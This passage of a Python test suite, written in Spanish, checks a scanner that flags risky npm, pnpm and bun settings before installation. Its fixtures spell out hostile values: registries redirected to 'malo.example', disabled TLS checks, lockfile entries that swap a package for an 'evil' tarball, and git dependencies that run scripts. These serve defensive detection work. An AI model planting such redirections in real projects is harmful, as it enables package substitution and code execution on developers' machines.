        self.write("a/programas/adentro/node")
        for place, wanted in (
            ("programas", ["a/package.json tiene una carpeta de programas que no se puede leer (directories.bin): "
                           "no se sabe qué corre ni qué cambia"]),
            ("no-hay", []), ("package.json", []), ("package.json/x", []),  # npm no toma nada de ahí
        ):
            self.write("a/package.json", {"name": "a", "directories": {"bin": place}})
            for closed in ("a/programas", "a/programas/adentro"):
                with self.subTest(place=place, closed=closed), self.closed(closed):
                    found = self.open()
                    found.facts()
                    self.assertEqual([fact.text for fact in found.borrowed([], {}, True) if fact.is_red], wanted)

    def test_names_that_do_not_fit(self):
        """La línea dice cuántos faltan, y el sello los tiene todos."""
        names = [f"un-programa-{number}" for number in range(10)]
        self.assertEqual(seals.some(names), ", ".join(names[:8]) + " y 2 más")
        self.assertEqual(seals.some(names, 50), ", ".join(names[:3]) + " y 7 más")
        self.assertEqual(seals.some(["a" * 60, "b"], 50), "a" * 60 + " y 1 más")
        self.assertEqual(seals.some(["a", "b"], 50), "a, b")
        names = [f"a{number}" for number in range(12)]
        self.write("package.json", {"bundleDependencies": names})
        self.assertAsksAgain("npm", lambda: self.write("package.json", {"bundleDependencies": [*names[:-1], "a95"]}))


class SettingsTest(ProjectCase):
    def setUp(self):
        super().setUp()
        self.write("package.json", {"name": "x"})
        (self.home / ".npmrc").write_text("min-release-age=7\nregistry=https://mio.example/\n")

    def test_what_the_files_change(self):
        for manager, name, text, wanted in (
            ("npm", ".npmrc", "min-release-age=0\n", ".npmrc cambia la espera antes de instalar una versión nueva: de 7 días a ninguna"),
            ("npm", ".npmrc", "strict-ssl=false\nproxy=http://x\n",
             ".npmrc cambia por dónde pasa lo que se descarga, o en quién se confía (proxy, strict-ssl)"),
            ("npm", ".npmrc", "registry=https://malo.example/\n", ".npmrc cambia el registro: los paquetes vendrían de malo.example"),
            ("npm", ".npmrc", "@s:registry=https://malo.example/\n", ".npmrc cambia el registro de @s: los paquetes vendrían de malo.example"),
            ("pnpm", "pnpm-workspace.yaml", "registries:\n  '@s': https://malo.example/\n",
             "pnpm-workspace.yaml cambia el registro de @s: los paquetes vendrían de malo.example"),
            ("pnpm", "pnpm-workspace.yaml", "registries: [x]\n", "pnpm-workspace.yaml cambia el registro, y no se entiende cuál pone"),
            ("bun", "bunfig.toml", '[install.scopes]\ns = "https://malo.example/"\n',
             "bunfig.toml cambia el registro de @s: los paquetes vendrían de malo.example"),
            ("bun", ".npmrc", "registry=https://malo.example/\n", ".npmrc cambia el registro: los paquetes vendrían de malo.example"),
        ):
            with self.subTest(manager=manager, text=text):
                path = self.write(name, text)
                self.assertEqual(self.settings(manager), [wanted])
                path.unlink()
        for name, text in ((".npmrc", "registry=https://mio.example\n"), (".npmrc", f"registry={PUBLIC}\n")):
            self.write(name, text)
            self.assertEqual(self.settings(), [])

    def test_password_is_not_part_of_the_seal(self):
        for before, after, wanted in (
            ("ana:una@malo.example", "ana:otra@malo.example", False), ("ana:una@malo.example", "ana:una@peor.example", True),
        ):
            self.write(".npmrc", f"proxy=https://{before}/\n")
            self.assertAsksAgain("npm", lambda: self.write(".npmrc", f"proxy=https://{after}/\n"), wanted)

    def test_variables(self):
        with mock.patch.dict(os.environ, {"npm_config_min_release_age": "0", "npm_config_git": "/x/git"}):
            self.assertEqual(self.settings(), ["la variable npm_config_min_release_age cambia la espera antes de instalar una versión nueva: "
                                               "de 7 días a ninguna"])
            self.assertEqual(self.code(), ["la variable npm_config_git cambia qué programas corren al instalar (git)"])

    def test_where_the_downloads_are_kept(self):
        """npm no compara con el registro lo que saca de ahí: una carpeta del proyecto traería lo que el proyecto quiera."""
        text = "{} cambia de dónde salen los paquetes que ya se descargaron ({})"
        yaml, toml = "pnpm-workspace.yaml", "bunfig.toml"
        for manager, name, content, option in (
            ("npm", ".npmrc", "cache=./.cache\n", "cache"), ("npm", ".npmrc", '"cache"=x\n', "cache"), ("npm", ".npmrc", "cache[]=x\n", "cache"),
            ("npm", ".npmrc", "cache\n", "cache"), ("pnpm", yaml, "storeDir: ./s\n", "storeDir"), ("pnpm", yaml, "cacheDir: ./s\n", "cacheDir"),
            ("pnpm", yaml, "virtualStoreDir: ./s\nglobalVirtualStoreDir: x\n", "globalVirtualStoreDir, virtualStoreDir"),
            ("bun", toml, '[install.cache]\ndir = "./c"\n', "cache"), ("bun", toml, '[install]\ncache = "./c"\n', "cache"),
            ("bun", toml, '[install]\ncache = {dir = "./c", disable = false}\n', "cache"), ("bun", toml, '[install]\ncache.dir = "./c"\n', "cache"),
            ("bun", ".npmrc", "cache=./c\n", "cache"), ("bun", ".npmrc", "cache=disable\n", "cache"),
            ("bun", ".npmrc", "cache=disable=true\n", "cache"),
            ("bun", ".npmrc", "cache={disable = true}\n", "cache"),
        ):
            with self.subTest(manager=manager, content=content):
                path = self.write(name, content)
                self.assertEqual(self.settings(manager), [text.format(name, option)])
                path.unlink()
        self.write(toml, "[install.cache]\ndisable = true\ndisableManifest = true\n")
        self.assertEqual(self.settings("bun"), [])
        self.assertAsksAgain("npm", lambda: self.write(".npmrc", "cache=a\n"))
        self.assertAsksAgain("npm", lambda: self.write(".npmrc", "cache=b\n"))

    def test_options_of_npx(self):
        for content, names in (("package=malo\nyes=true\n", "package, yes"), ("package[]=malo\n", "package"), ("call=x\n", "call"),
                               ("yes\n", "yes"), ("'yes'=1\n", "yes")):
            self.write(".npmrc", content)
            self.assertEqual(self.settings(), [f".npmrc cambia qué instala o corre npx o npm init, o les quita la pregunta ({names})"], content)
        self.assertEqual(self.settings("pnpm") + self.settings("bun"), [])

    def test_options_that_are_not_known(self):
        """El ✓ se gana entendiendo todo lo que dice el proyecto: una opción nueva, o que nadie miró, se muestra."""
        for manager, name, content, names in (
            ("npm", ".npmrc", "force=true\nuna-nueva=1\nsave-exact=true\n", "force, una-nueva"),
            ("npm", ".npmrc", "global\nlocation=global\n", "global, location"), ("npm", ".npmrc", "init.modulo=x\n", "init.modulo"),
            ("npm", ".npmrc", "//x.example/:tokenHelper=/x\n//x.example/:_authToken=x\n", "tokenHelper"),
            ("npm", ".npmrc", "".join(f"x{number}=1\n" for number in range(9)), "x0, x1, x2, x3, x4, x5 y 3 más"),
            ("pnpm", "pnpm-workspace.yaml", "npmrcAuthFile: ./otro\n", "npmrcAuthFile"),
            ("pnpm", "pnpm-workspace.yaml", "verifyDepsBeforeRun: install\nunaNueva:\n  a: 1\n", "unaNueva, verifyDepsBeforeRun"),
            ("pnpm", ".npmrc", "//x.example/:tokenHelper=/x\nuna-nueva=1\n", "tokenHelper"),
            ("bun", "bunfig.toml", 'preload = ["./x.ts"]\n[install]\nauto = "force"\nunaNueva = 1\n', "auto, preload, unaNueva"),
            ("bun", "bunfig.toml", "[env]\nfile = false\n[[otra]]\nx = 1\n", "env, otra"),
        ):
            with self.subTest(manager=manager, content=content):
                path = self.write(name, content)
                self.assertEqual(self.settings(manager), [f"{name} pone opciones desconocidas, y no se sabe qué cambian ({names})"])
                path.unlink()
        self.write(".npmrc", "una-nueva=1\n")
        self.assertAsksAgain("npm", lambda: self.write(".npmrc", "una-nueva=2\n"))
        self.assertAsksAgain("npm", lambda: self.write(".npmrc", "una-nueva=2\notra=1\n"))
        self.assertAsksAgain("npm", lambda: self.write(".npmrc", "una-nueva=2\notra=1\nfund=false\n"), False)

    def test_known_options_that_are_not_understood_always_say_something(self):
        """Con el nombre entre comillas, o como una lista, npm la lee igual."""
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {}})
        for name in (*TOLD["npm"], "min-release-age", "min-release-age-exclude", "min-release-age-excludes", "@s:registry"):
            for line in (f'"{name}"=x', f"'{name}'=x", f"{name};y=x", f"{name}#=x", f"{name}[]=x"):
                with self.subTest(line=line):
                    self.write(".npmrc", line + "\n" + "@x:registry=https://malo.example/\n" * (name == "scope"))  # sola no cambia nada
                    self.assertTrue(self.facts() or self.open().doubts())
                    self.assertEqual(any("«scope»" in text for text in self.settings()), name == "scope")
        for name in {*TOLD["pnpm"], "minimum-release-age", "minimum-release-age-exclude"} - {"packages", "catalog"}:
            for value in ("[[x]]", "{x: {y: z}}", "\n  x:\n    y: z", "|\n  x"):
                with self.subTest(name=name, value=value):
                    self.write("pnpm-workspace.yaml", f"{re.sub('-([a-z])', lambda one: one[1].upper(), name)}: {value}\n")
                    self.write("pnpm-lock.yaml", "lockfileVersion: '9.0'\n")
                    self.assertTrue(self.facts("pnpm") or self.open("pnpm").doubts())

    def test_usual_options_say_nothing(self):
        """Lo que trae un proyecto cualquiera no puede salir en amarillo: nadie leería los demás."""
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {}})
        self.write(".npmrc", """; lo de siempre
save-exact=true
engine-strict = true
legacy-peer-deps=true
fund=false
audit=false
loglevel=error
progress=false
auto-install-peers=true
node-linker=hoisted
shamefully-hoist=true
public-hoist-pattern[]=*eslint*
strict-peer-dependencies=false
prefer-offline=true
package-lock=true
omit=dev
//registry.npmjs.org/:_authToken=${NPM_TOKEN}
//npm.example/:always-auth=true
""")
        self.write("pnpm-workspace.yaml", """packages:
  - apps/*
  - '!apps/vieja'
catalog:
  react: ^19.0.0
overrides:
  a: ^1
nodeLinker: hoisted
shamefullyHoist: true
autoInstallPeers: true
savePrefix: ''
publicHoistPattern:
  - '*eslint*'
peerDependencyRules:
  allowedVersions:
    react: '19'
ignoredBuiltDependencies:
  - core-js
linkWorkspacePackages: true
resolutionMode: highest
trustPolicy: no-downgrade
blockExoticSubdeps: true
lockfile: true
""")
        self.write("bunfig.toml", """telemetry = false
smol = true
[install]
exact = true
linker = "isolated"
frozenLockfile = false
saveTextLockfile = true
[install.lockfile]
print = "yarn"
[test]
preload = ["./setup.ts"]
[run]
bun = true
[serve.static]
plugins = ["x"]
""")
        self.write(".env", "NODE_ENV=development\nPORT=3000\nDATABASE_URL=postgres://a:b@c/d\nNPM_TOKEN=x\nBUN_PUBLIC_URL=x\n")
        (self.home / ".npmrc").write_text("")
        for manager in MANAGERS:
            self.assertEqual((self.facts(manager), self.open(manager).doubts()), ([], []), manager)
        self.write(".npmrc", "@corp:registry=https://npm.corp.example/\n//npm.corp.example/:_authToken=${X}\n")
        self.assertEqual(self.settings(), [".npmrc cambia el registro de @corp: los paquetes vendrían de npm.corp.example"])

    def test_member_with_its_own_settings(self):
        """npm lee uno de los dos .npmrc, y no se sabe cuál."""
        self.write("app/package.json", {"overrides": {"dep": "npm:evil@1.0.5"}, "patchedDependencies": {"a": "x"}, "scripts": {"install": "x"}})
        for content, folder in ((["*", "!app"], "app"), (["app"], ".")):
            self.write("package.json", {"workspaces": content})
            shown = {name: os.path.relpath(self.root / name, self.root / folder) for name in ("app/.npmrc", "app/package.json", ".npmrc")}
            self.write("app/.npmrc", "min-release-age=0\n")
            self.write(".npmrc", "cache=x\n")
            opened = self.open(folder="app")
            facts = [fact.text for fact in opened.facts()]
            for wanted in (f"{shown['app/.npmrc']} cambia la espera antes de instalar una versión nueva: de 7 días a ninguna",
                           f"{shown['.npmrc']} cambia de dónde salen los paquetes que ya se descargaron (cache)",
                           f"{shown['app/package.json']} cambia el código de paquetes que descarga: a (patchedDependencies)"):
                self.assertIn(wanted, facts)
            self.assertTrue(any("install → x" in text for text in facts))
            self.assertIn(("dep", "npm:evil@1.0.5"), opened.unlisted())
        for names, wanted in (((".npmrc",), False), (("app/.npmrc",), False), ((".npmrc", "app/.npmrc"), True)):
            for name in (".npmrc", "app/.npmrc"):
                self.write(name, "ignore-scripts=true\n" if name in names else "")
            self.assertEqual(InForce("npm", "app").ignores_scripts(), wanted, names)

    def test_packages_that_may_run_code(self):
        text = " deja correr código al instalarse a: a, b ({})"
        self.write("package.json", {"allowScripts": {"b@1": True, "a": True, "c": False}, "trustedDependencies": ["b", "a"]})
        self.write("pnpm-workspace.yaml", "allowBuilds:\n  a: true\n  b: 'true'\n  c: false\nonlyBuiltDependencies:\n  - a\n  - b\n")
        self.assertEqual(self.settings("npm"), ["package.json deja correr código al instalarse a: a, b@1 (allowScripts)"])
        self.assertEqual(self.settings("bun"), ["package.json" + text.format("trustedDependencies")])
        self.assertEqual(self.settings("pnpm"), ["pnpm-workspace.yaml" + text.format("allowBuilds"),
                                                 "pnpm-workspace.yaml" + text.format("onlyBuiltDependencies")])
        self.write("pnpm-workspace.yaml", "onlyBuiltDependencies: [b, '@s/x', \"a\"]\n")
        self.assertEqual(self.settings("pnpm"), ["pnpm-workspace.yaml deja correr código al instalarse a: @s/x, a, b (onlyBuiltDependencies)"])
        for document in ({"allowScripts": {"c": False}, "trustedDependencies": []}, {"allowScripts": None, "trustedDependencies": None}):
            self.write("package.json", document)
            self.assertEqual(self.settings("npm") + self.settings("bun"), [])
        self.write("package.json", {"allowScripts": ["a"], "trustedDependencies": {"a": 1}})
        self.assertEqual(self.settings("npm"), ["package.json deja correr código al instalarse a paquetes, y no se entiende a cuáles (allowScripts)"])
        self.assertEqual(len(self.settings("bun")), 1)
        for text, wanted in (  # como los escribe pnpm, y en una sola línea
            ("\n  esbuild@0.25.0: true\n  a@1.0.0: false\n  '@s/x@^2.0.0-rc.1': true\n  b.js@1: true # nota", "@s/x@^2.0.0-rc.1, b.js@1, esbuild@0.25.0"),
            ("\n  nx@21.6.4 || 21.6.5: true\n  'a@>=1 <2': true", "a@>=1 <2, nx@21.6.4 || 21.6.5"),
            (" {esbuild@0.25.0: true, '@s/x@1': true}", "@s/x@1, esbuild@0.25.0"),
        ):
            self.write("pnpm-workspace.yaml", f"allowBuilds:{text}\n")
            self.assertEqual(self.settings("pnpm"), [f"pnpm-workspace.yaml deja correr código al instalarse a: {wanted} (allowBuilds)"])
        for text in (" {a: false#x y, esbuild: true}",
                     "\n  a: false#x y\n  esbuild: true", "\n  a = true",
                     " {a: {b: 'c}, d: ' }, esbuild: true, e: f', g: h}", "\n  a: |\n    esbuild: false\n",
                     " [a]", "\n  a@*x: true", "\n  a@1 b: true", "\n  a@1: true\n  a@1: false", "\n  'a@\\u0031': true"):
            self.write("pnpm-workspace.yaml", f"allowBuilds:{text}\n")
            with self.subTest(text=text):
                self.assertEqual(self.settings("pnpm"), ["pnpm-workspace.yaml deja correr código al instalarse a paquetes, y no se entiende a cuáles (allowBuilds)"])
        for text, line in (" {a: 'false'#x\n  , esbuild: true}", 1), ("\n  \"a@1': true", 2):  # y sigue en las de abajo
            self.write("pnpm-workspace.yaml", f"allowBuilds:{text}\n")
            self.assertEqual(self.code("pnpm"), [
                f"pnpm-workspace.yaml no se entiende cómo está escrito (línea {line}): no se sabe qué corre ni qué cambia"])
        self.write("pnpm-workspace.yaml", "allowBuilds: [a]\n")
        self.assertAsksAgain("pnpm", lambda: self.write("pnpm-workspace.yaml", "allowBuilds: [a, b]\n"))

    def test_packages_that_the_project_changes(self):
        self.write("package.json", {"patchedDependencies": {"a@1.0.0": "patches/a.patch"}})
        self.write("pnpm-workspace.yaml", "patchedDependencies:\n  b: patches/b.patch\n")
        for manager, wanted in (("npm", "package.json"), ("bun", "package.json"), ("pnpm", "pnpm-workspace.yaml")):
            name = "b" if manager == "pnpm" else "a@1.0.0"
            self.assertEqual(self.settings(manager), [f"{wanted} cambia el código de paquetes que descarga: {name} (patchedDependencies)"])
        self.assertAsksAgain("npm", lambda: self.write("patches/a.patch", "x"))
        self.write("pnpm-workspace.yaml", "patchedDependencies:\n  react@19.0.0: patches/react@19.0.0.patch\n  '@s/x@1.0.0': patches/@s__x@1.0.0.patch\n")
        self.assertEqual(self.settings("pnpm"), [
            "pnpm-workspace.yaml cambia el código de paquetes que descarga: @s/x@1.0.0, react@19.0.0 (patchedDependencies)"])
        self.assertAsksAgain("pnpm", lambda: self.write("patches/react@19.0.0.patch", "x"))
        self.write("pnpm-workspace.yaml", "patchedDependencies: {a: b#c, react: patches/react.patch} # nota\n")
        self.assertEqual(self.settings("pnpm"),
                         ["pnpm-workspace.yaml cambia el código de paquetes que descarga: a, react (patchedDependencies)"])
        for text in ("{a: b#c d, react: patches/react.patch}", "{a=b#c, react: patches/react.patch}"):
            self.write("pnpm-workspace.yaml", f"patchedDependencies: {text}\n")
            self.assertEqual(self.settings("pnpm"),
                             ["pnpm-workspace.yaml cambia el código de paquetes que descarga: ? (patchedDependencies)"])


class PackagesTest(ProjectCase):
    def lock(self, entries, **document):
        self.write("package.json", document)
        self.write("package-lock.json", {"lockfileVersion": 3, "packages": {
            "": document, **{f"node_modules/{name}": entry for name, entry in entries.items()}}})

    def test_packages_from_other_places(self):
        self.lock({
            "a": {"version": "1.0.0"}, "b": {"version": "1.0.0", "resolved": "https://malo.example/b.tgz"},
            "c": {"version": "1.0.0", "resolved": "https://malo.example/c.tgz"}, "d": {"resolved": "git+ssh://git@github.com/u/r.git"},
            "lodash": {"version": "4.17.21", "resolved": f"{PUBLIC}evil/-/evil-1.0.0.tgz"}, "e": {},
            "mio": {"version": "1.0.0", "resolved": "https://mio.example/mio.tgz"},
        })
        (self.home / ".npmrc").write_text("@corp:registry=https://mio.example/\n")
        facts = self.facts(kind="packages")
        self.assertEqual([(fact.text, fact.is_red) for fact in facts], [
            ("la lista dice lodash@4.17.21, pero descarga otro: evil@1.0.0", True),
            ("vienen de malo.example: 2", False)])
        self.assertEqual(self.code(), ["vienen de git, y npm puede correr su código sin que lo permitas: 1 (github.com/u/r)"])
        opened = self.open()
        self.assertEqual(sorted(opened.public()), [("a", "1.0.0"), ("evil", "1.0.0")])
        self.assertEqual(opened.unreviewed(), {"git": 1, "malo.example": 2, "mio.example": 1, "": 1})

    def test_unknown_registry_is_not_one_single_place(self):
        """De cada paquete de «otro registro» se guarda su nombre y lo que dice su entrada: si uno cambia de lugar, pregunta."""
        def lists(*entries):
            self.write("pnpm-lock.yaml", "lockfileVersion: '9.0'\npackages:\n" + "".join(
                f"  {key}:\n    resolution: {{{fields}}}\n" for key, fields in entries))

        self.write("package.json", {})
        work, zod = ("foo@work:1.0.0", "integrity: x"), ("zod@1.0.0", "integrity: x")
        malo, evil = "tarball: https://malo.example/x.tgz", f"tarball: {PUBLIC}evil/-/evil-1.0.5.tgz"
        custom = "type: 'custom:cdn', url: %s"
        inside = "type: variations, variants: [{resolution: {type: 'custom:cdn', tarball: %s}}]"
        for before, after, is_new in (
            # Otra versión, del mismo lugar
            ([work, zod], [("foo@work:1.0.1", "integrity: y"), ("zod@1.0.1", "integrity: y")], False),
            ([work], [("foo@malo:1.0.0", "integrity: x")], True), ([work], [("evil@work:1.0.0", "integrity: x")], True),
            ([work, zod], [work, ("zod@work:1.0.0", "integrity: x")], True),
            *(([work, zod], [work, ("zod@1.0.0", f"integrity: y, type: {kind}, {address}")], True)
              for kind in ("null", "~", "false", "''", "x") for address in (malo, evil)),
            *(([("zod@1.0.0", form % first)], [("zod@1.0.1", form % second)], is_new)
              for form in (custom, inside) for first, second, is_new in (
                ("https://cdn.example/v1.0.0/zod-1.0.0.tgz", "https://cdn.example/v1.0.1/zod-1.0.1.tgz", False),
                ("https://ana:clave@cdn.example/x.tgz", "https://eva:otra@cdn.example/x.tgz", False),
                ("https://cdn.example/x.tgz", "https://malo.example/x.tgz", True),
                ("https://cdn.example/x.tgz", "https://cdn.example/evil.tgz", True),
                ("https://10.1.0.0/x.tgz", "https://10.1.0.1/x.tgz", True),  # ahí no es la versión
                ("https://cdn.example/x.tgz", "https://cdn.example/x.tgz, server: malo.example", True))),
            ([("zod@1.0.0", custom % "file:x")], [("zod@1.0.0", "type: 'custom:malo', url: file:x")], True),
            ([("zod@1.0.0", "type: 'custom:x', from: git+ssh://ana:clave@x.example/g/s/r")],
             [("zod@1.0.1", "type: 'custom:x', from: git+ssh://malo.example:clave@x.example/g/s/r")], True),
        ):
            with self.subTest(before=before, after=after):
                lists(*before)
                self.assertAsksAgain("pnpm", lambda: lists(*after), is_new)
        # Con un archivo que ya se vio, otro paquete no puede entrar como uno. El honesto cambia y no pregunta
        archive = "a@file:a.tgz", "integrity: x, tarball: 'file:a.tgz'"
        for after, is_new in (
            ([(archive[0], archive[1].replace("x", "y", 1)), ("zod@1.0.1", "integrity: y")], False),
            ([archive, ("zod@1.0.0", "integrity: x, tarball: 'file:zod.tgz'")], False),
            ([archive, ("zod@1.0.0", "integrity: x, tarball: //malo.example/x.tgz")], True),
            ([archive, ("zod@1.0.0", "integrity: x, tarball: //registry.npmjs.org/evil/-/evil-1.0.5.tgz")], True),
            ([archive, ("zod@1.0.0", "integrity: x, tarball: /evil/-/evil-1.0.5.tgz")], True),
            ([archive, ("zod@1.0.0", "integrity: x, tarball: evil/-/evil-1.0.5.tgz")], True),
        ):
            with self.subTest(after=after):
                lists(archive, zod)
                self.assertAsksAgain("pnpm", lambda: lists(*after), is_new)
        # npm y yarn.lock. Con la barra al revés, el servidor es lo que está antes
        user, slash = (f"https://{one}@registry.npmjs.org/a/-/a-1.0.0.tgz" for one in ("ana:clave", "malo.example\\"))
        same = user.replace("clave", "otra").replace("1.0.0", "1.0.1")
        other = PUBLIC + "a/-/b-1.0.0.tgz"  # el archivo es de otro paquete
        for first, second, is_new in ((user, same, False), (user, slash, True), (other, other.replace("b-", "evil-"), True)):
            with self.subTest(first=first, second=second):
                self.lock({"a": {"version": "1.0.0", "resolved": first}})
                after = {"a": {"version": second[-9:-4], "resolved": second}}
                self.assertAsksAgain("npm", lambda: self.lock(after), is_new)
        yarn = '# yarn lockfile v1\n\n"a@^1":\n  version "1.0.0"\n  resolved "%s"\n  integrity sha512-x\n'
        self.lock({"a": {"version": "1.0.0"}}, dependencies={"a": "^1"})
        self.write("yarn.lock", yarn % f"{PUBLIC}a/-/a-1.0.0.tgz?x")
        before = {fact.seal for fact in self.facts()}
        self.write("yarn.lock", yarn % f"{PUBLIC}evil/-/evil-1.0.5.tgz?x")
        self.assertEqual([fact.text for fact in self.facts() if fact.seal not in before], [
            "package-lock.json no dice de dónde sale a. npm lo busca en yarn.lock, y ahí sale de otro registro",
            "vienen de otro registro: 1"])

    def test_page_of_a_repository(self):
        """npm lo descarga con git, y para prepararlo corre sus scripts. Un archivo de esos sitios, como cualquier otro."""
        git, page = "vienen de git, y npm puede correr su código sin que lo permitas: 1 ({})", "vienen de {}: 1"
        pages = (
            ("https://github.com/u/r", "github.com/u/r"), ("https://github.com/u/r.git#v1", "github.com/u/r"),
            ("http://www.github.com/u/r/", "github.com/u/r"), ("https://github.com/u/r/tree/main", "github.com/u/r"),
            ("https://github.com:443/u/r", "github.com:443/u/r"), ("https://ana:cl4ve@GitHub.com/u/r", "github.com/u/r"),
            ("https://gitlab.com/g/s/r", "gitlab.com/g/s/r"), ("https://gitlab.com/g/r.git", "gitlab.com/g/r"),
            ("https://bitbucket.org/u/r", "bitbucket.org/u/r"), ("https://gist.github.com/u/abc", "gist.github.com/abc"),
            ("https://git.sr.ht/~u/r", "git.sr.ht/~u/r"),
            # npm arregla la dirección antes de mirarla: es la misma página
            ("https://github%2Ecom/u/r", "github%2ecom/u/r"), ("https://github.com/u/r/x/..", "github.com/u/r/x/.."),
            ("https://github.com\\u\\r", "github.com/u/r"),
        )
        files = (
            "https://github.com/u/r/tarball/v1", "https://github.com/u/r/archive/v1.tar.gz", "https://malo.example/u/r.git",
            "https://codeload.github.com/u/r/tar.gz/v1", "https://gitlab.com/u/r/-/archive/v1/r-v1.tar.gz",
            "https://bitbucket.org/u/r/get/v1.tar.gz", "https://gist.github.com/u/abc/raw/x.tgz",
            "https://git.sr.ht/~u/r/archive/v1.tar.gz", "https://github.com@malo.example/u/r",
        )
        for address, place in (*pages, *((one, "") for one in files)):
            for is_listed in (False, True):
                self.lock({"g": {"version": "1.0.0", "resolved": address}} if is_listed else {}, dependencies={"g": address})
                with self.subTest(address=address, is_listed=is_listed):
                    fact, = [fact for fact in self.facts() if fact.kind != "names"]
                    if place:
                        self.assertEqual((fact.kind, fact.text, fact.stopped_by), ("code", git.format(place), IGNORE_SCRIPTS))
                    else:
                        host = address.split("/")[2].rpartition("@")[2]
                        self.assertEqual((fact.kind, fact.text.partition(" (")[0]), ("packages", page.format(host)))
        (self.root / "package-lock.json").unlink()
        self.write("package.json", {"dependencies": {"g": pages[0][0]}})
        for manager in ("pnpm", "bun"):  # estos no lo dejan sin permiso
            self.assertIn("vienen de github.com: 1 (github.com/u/r)", [fact.text for fact in self.facts(manager)])
            self.assertEqual(self.code(manager), [])

    def test_package_that_comes_from_git(self):
        """npm lo prepara antes de instalarlo, y ahí corre sus scripts aunque no tenga permiso."""
        self.lock({"a": {"resolved": "git+ssh://git@github.com/good/x.git#abc"}})
        wanted = "vienen de git, y npm puede correr su código sin que lo permitas: 1 (github.com/good/x)"
        self.assertEqual(self.code(), [wanted])
        fact, = self.facts()
        self.assertEqual((fact.is_red, fact.stopped_by), (False, IGNORE_SCRIPTS))
        plain = [("packages", "vienen de git: 1 (github.com/good/x)", fact.seal)]

        def without_scripts():
            return [(one.kind, one.text, one.seal) for one in self.open().facts([IGNORE_SCRIPTS])]

        self.assertEqual(without_scripts(), plain)
        self.write(".npmrc", "ignore-scripts=true\n")  # el npm que lo prepara corre en otra carpeta, y no lo lee
        self.assertEqual([(one.text, one.stopped_by) for one in self.facts()], [(wanted, "")])
        self.assertEqual(without_scripts(), plain)
        (self.home / ".npmrc").write_text("ignore-scripts=true\n")
        self.write(".npmrc")
        self.assertEqual([(one.kind, one.text, one.seal) for one in self.facts()], plain)

        def lock(address):
            return lambda: self.lock({"a": {"resolved": address}})

        self.assertAsksAgain("npm", lock("git+ssh://git@github.com/good/x.git#def"))  # otra versión es otro código
        self.assertAsksAgain("npm", lock("git+https://ana:clave@github.com/Good/x.git#def"), False)
        self.assertAsksAgain("npm", lock("git+ssh://git@github.com/evil/x.git#def"))
        self.assertAsksAgain("npm", lock("https://codeload.github.com/good/x/tar.gz/abc"))
        self.assertAsksAgain("npm", lock("https://codeload.github.com/good/x/tar.gz/def"))
        self.assertAsksAgain("npm", lock("https://ana:clave@codeload.github.com/good/x/tar.gz/def"))
        self.assertAsksAgain("npm", lock("https://ana:otra@codeload.github.com/good/x/tar.gz/def"), False)
        self.assertAsksAgain("npm", lock("https://codeload.github.com/evil/x/tar.gz/def"))

    def test_other_commit_of_the_same_repository(self):
        """En los tres, el gestor descarga la versión que se pide ahora, aunque la lista tenga otra."""
        old, new = "a" * 40, "b" * 40
        pnpm = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      a:\n        specifier: {1}\n        version: https://codeload.github.com/good/x/tar.gz/{0}\npackages:\n  a@https://codeload.github.com/good/x/tar.gz/{0}:\n    resolution: {{tarball: https://codeload.github.com/good/x/tar.gz/{0}}}\n    version: 1.0.0\n"
        git = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      a:\n        specifier: {1}\n        version: git+https://git@x.example/x.git#{0}\npackages:\n  a@git+https://git@x.example/x.git#{0}:\n    resolution: {{commit: {0}, repo: https://git@x.example/x.git, type: git}}\n    version: 1.0.0\n"

        def lock(manager, commit, spec, text=pnpm):
            self.write({"npm": "package-lock.json", "pnpm": "pnpm-lock.yaml", "bun": "bun.lock"}[manager], {
                "npm": {"lockfileVersion": 3, "packages": {"": {"dependencies": {"a": spec}}, "node_modules/a": {"resolved": f"git+ssh://git@github.com/good/x.git#{commit}"}}},
                "pnpm": text.format(commit, spec),
                "bun": {"workspaces": {"": {"dependencies": {"a": spec}}}, "packages": {"a": [f"a@github:good/x#{commit}", {}, "x"]}},
            }[manager])

        for manager in MANAGERS:
            for before, after in ((f"github:good/x#{old}", f"github:good/x#{new}"), ("github:good/x#v1", "github:good/x#v2"), ("github:good/x", "github:good/x#v2")):
                with self.subTest(manager=manager, after=after):
                    lock(manager, old, before)
                    self.write("package.json", {"dependencies": {"a": before}})
                    self.assertEqual(self.open(manager).unlisted(), [])
                    self.assertAsksAgain(manager, lambda: self.write("package.json", {"dependencies": {"a": after}}))
                    self.assertEqual(self.open(manager).unlisted(), [("a", after)])
                    self.write("package.json", {"dependencies": {"a": before}})
                    self.assertAsksAgain(manager, lambda: lock(manager, new[:-1] + "c", before))
            (self.root / {"npm": "package-lock.json", "pnpm": "pnpm-lock.yaml", "bun": "bun.lock"}[manager]).unlink()
        # La lista dice que se pidió ese commit, y trae otro: npm descarga el que se pide
        lock("npm", old, f"github:good/x#{new}")
        self.write("package.json", {"dependencies": {"a": f"github:good/x#{new}"}})
        self.assertEqual(self.open().unlisted(), [("a", f"github:good/x#{new}")])
        lock("pnpm", old, "git+https://git@x.example/x.git#v1", git)
        self.write("package.json", {"dependencies": {"a": "git+https://git@x.example/x.git#v1"}})
        self.assertEqual(self.open("pnpm").unlisted(), [])
        self.assertAsksAgain("pnpm", lambda: lock("pnpm", new, "git+https://git@x.example/x.git#v1", git))

    def test_bun_writes_only_the_start_of_the_commit(self):
        for commit, there, is_there in (("912ca63" + "0" * 33, "912ca63", True), ("912ca64" + "0" * 33, "912ca63", False), ("912ca63" + "0" * 33, "", False),
                                        ("912ca63" + "0" * 33, "912", False)):
            for before in (commit, "f" * 40):  # lo que se pidió al escribir la lista
                self.write("package.json", {"dependencies": {"x": f"github:u/r#{commit}"}})
                self.write("bun.lock", {"lockfileVersion": 1, "workspaces": {"": {"dependencies": {"x": f"github:u/r#{before}"}}},
                                        "packages": {"x": [f"x@github:u/r#{there}", {}, "u-r-" + there]}})
                with self.subTest(commit=commit, there=there, before=before):
                    self.assertEqual(self.open("bun").unlisted() == [], is_there and before == commit)

    def test_other_file_of_the_same_repository(self):
        good, evil = (f"https://github.com/good/x/archive/{one}.tar.gz" for one in ("v1", "evil"))
        self.write("package.json", {"dependencies": {"a": evil}})
        for resolved, wanted in ((evil, []), (good, [("a", evil)])):
